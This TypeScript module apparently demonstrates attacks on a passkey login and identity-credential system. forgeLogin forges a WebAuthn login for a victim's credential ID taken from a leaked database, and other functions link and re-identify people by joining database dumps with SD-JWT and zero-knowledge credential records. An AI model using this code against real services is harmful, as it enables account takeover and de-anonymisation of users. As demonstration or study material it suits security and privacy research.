import { api } from './api';
import { fromB64u, sha256, toB64u, utf8 } from './encoding';

export type Dump = Record<string, Record<string, unknown>[]>;

/** r||s as produced by WebCrypto, re-encoded as the DER signature WebAuthn expects. */
function toDer(raw: Uint8Array): Uint8Array {
  const integer = (part: Uint8Array) => {
    let i = 0;
    while (i < part.length - 1 && part[i] === 0) i++;
    const body = part.slice(i);
    const padded = body[0] & 0x80 ? [0, ...body] : [...body];
    return [0x02, padded.length, ...padded];
  };
  const body = [...integer(raw.slice(0, 32)), ...integer(raw.slice(32))];
  return Uint8Array.from([0x30, body.length, ...body]);
}

/**
 * What an attacker holding the leaked database can do: answer a real login challenge for the victim's
 * credential ID, signed with the attacker's own key because the private key is not in the database.
 */
export async function forgeLogin(shop: string, shopOrigin: string, credential: Record<string, unknown>): Promise<void> {
  const { publicKey } = await api<{ publicKey: { challenge: string } }>(`/${shop}/api/login/options`, {});
  const rpIdHash = await sha256(utf8(new URL(shopOrigin).hostname));
  const authenticatorData = Uint8Array.from([...rpIdHash, 0x05, 0x7f, 0xff, 0xff, 0xff]);
  const clientData = utf8(JSON.stringify(
    { type: 'webauthn.get', challenge: publicKey.challenge, origin: shopOrigin, crossOrigin: false }));
  const attacker = await crypto.subtle.generateKey({ name: 'ECDSA', namedCurve: 'P-256' }, false, ['sign']);
  const signed = Uint8Array.from([...authenticatorData, ...await sha256(clientData)]);
  const signature = new Uint8Array(await crypto.subtle.sign({ name: 'ECDSA', hash: 'SHA-256' }, attacker.privateKey, signed));
  const id = String(credential.CREDENTIAL_ID);
  await api(`/${shop}/api/login/verify`, {
    credential: JSON.stringify({
      id, rawId: id, type: 'public-key', clientExtensionResults: {},
      response: {
        clientDataJSON: toB64u(clientData),
        authenticatorData: toB64u(authenticatorData),
        signature: toB64u(toDer(signature)),
        userHandle: toB64u(fromB64u(String(credential.USER_HANDLE))),
      },
    }),
  });
}

/** Values that appear in both databases, which is what a naive join would use to link people. */
export function sharedValues(a: Dump, b: Dump, tables: string[]): string[] {
  const ignored = new Set(['STATUS', 'ITEM', 'SIGN_COUNT', 'CREATED_AT']);
  const values = (dump: Dump) => new Set(tables.flatMap((t) => (dump[t] ?? []).flatMap((row) =>
    Object.entries(row).filter(([k, v]) => !ignored.has(k) && v !== null).map(([k, v]) => `${k}=${v}`))));
  const other = values(b);
  return [...values(a)].filter((v) => other.has(v));
}

export type IssuerRecords = {
  sdJwt: { STATUS_INDEX: number; PERSONA_ID: string }[];
  zk: { PERSONA_ID: string; EXPIRES_AT: number; SIGNATURE: string }[];
};

/** A shop that kept what it was shown, and an issuer that kept what it issued, compare notes. */
export function matchRecords(shop: string, dump: Dump, records: IssuerRecords): string[] {
  return (dump.captured_presentations ?? []).map((row) => {
    const received = String(row.RECEIVED);
    if (row.KIND === 'sdjwt') {
      const payload = received.split('~')[0].split('.')[1];
      const index = JSON.parse(new TextDecoder().decode(fromB64u(payload))).status_index;
      const found = records.sdJwt.find((r) => r.STATUS_INDEX === index);
      return `[맞대기] ${shop} SD-JWT 증명 → 증명 번호 ${index} = ${found ? found.PERSONA_ID : '기록 없음'}`;
    }
    const [expiresAt, proof] = received.split('.');
    const hex = (bytes: Uint8Array) => Array.from(bytes, (b) => b.toString(16).padStart(2, '0')).join('');
    const shown = hex(fromB64u(proof));
    // Looks for any 16-byte piece of any issued signature inside the proof.
    const traced = records.zk.filter((r) => {
      const signature = fromB64u(r.SIGNATURE);
      return Array.from({ length: signature.length - 15 }, (_, i) => hex(signature.slice(i, i + 16)))
        .some((piece) => shown.includes(piece));
    });
    const group = [...new Set(records.zk.filter((r) => String(r.EXPIRES_AT) === expiresAt).map((r) => r.PERSONA_ID))];
    return `[맞대기] ${shop} 영지식 증명 → 발급 서명과 일치 ${traced.length}건, 같은 만료 시각을 받은 사람 ${group.length}명 (${group.join(', ')})`
      + (group.length === 1 ? ' — 한 명뿐이라 만료 시각만으로 추려집니다' : '');
  });
}
